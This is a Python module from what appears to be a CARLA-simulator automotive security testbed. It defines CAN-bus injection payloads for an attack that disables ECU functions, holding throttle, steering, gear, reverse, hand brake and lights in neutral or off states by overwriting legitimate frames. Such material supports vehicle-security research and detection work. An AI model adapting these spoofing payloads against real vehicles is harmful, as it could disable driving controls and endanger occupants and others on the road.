"""Payload definitions for the ECU Functionality Disabling attack (Availability — A1).

The attack targets a *single* ECU function and holds it in a neutral / off state by
injecting the frame below at a rate higher than the legitimate cycle time defined in
the DBC. Because the receiving node acts on the most recently received frame, every
legitimate update is immediately overwritten, so the targeted function becomes
unavailable to the driver while the rest of the bus keeps working normally.

This is a *targeted availability* attack: unlike Denial of Service (which floods the
whole bus with a high-priority ID), it disables one specific capability by spoofing a
legitimate, low-level control message with a value that neutralizes the feature.

Each entry mirrors the message IDs defined in ``data/carla.dbc`` and used by
``attacks/reverse_engineering.py``:

    "target": {
        "id":          arbitration ID of the control message (legitimate),
        "payload":     bytes that hold the function in its disabled / neutral state,
        "description": what the driver loses while the attack runs,
    }
"""

ECU_DISABLE_TARGETS = {
    "throttle": {
        "id": 0x600,                         # THROTTLE  (DBC id 1536, DLC 4)
        "payload": [0x00, 0x00, 0x00, 0x00],  # throttle held at 0 -> vehicle cannot accelerate
        "description": "acceleration disabled (throttle pinned to 0)",
    },
    "steering": {
        "id": 0x602,                         # STEER     (DBC id 1538, DLC 4)
        "payload": [0x80, 0x00, 0x00, 0x00],  # 0x80 ~ centered wheel -> steering input ignored
        "description": "steering disabled (wheel forced to center)",
    },
    "gear": {
        "id": 0x607,                         # GEAR      (DBC id 1543, DLC 4)
        "payload": [0x00, 0x00, 0x00, 0x00],  # gear held at 0 (neutral) -> gear changes ignored
        "description": "gear selection disabled (held in neutral)",
    },
    "reverse": {
        "id": 0x603,                         # REVERSE   (DBC id 1539, DLC 1)
        "payload": [0x00],                    # reverse kept off -> driver cannot engage reverse
        "description": "reverse gear disabled (kept off)",
    },
    "hand_brake": {
        "id": 0x604,                         # HAND_BRAKE (DBC id 1540, DLC 1)
        "payload": [0x00],                    # hand brake kept released -> cannot be engaged
        "description": "hand brake disabled (kept released)",
    },
    "lights": {
        "id": 0x60D,                         # GENERAL_LIGHTS (DBC id 1549, DLC 2)
        "payload": [0x00, 0x00],              # every light bit cleared -> all lights forced off
        "description": "all lights disabled (forced off)",
    },
}
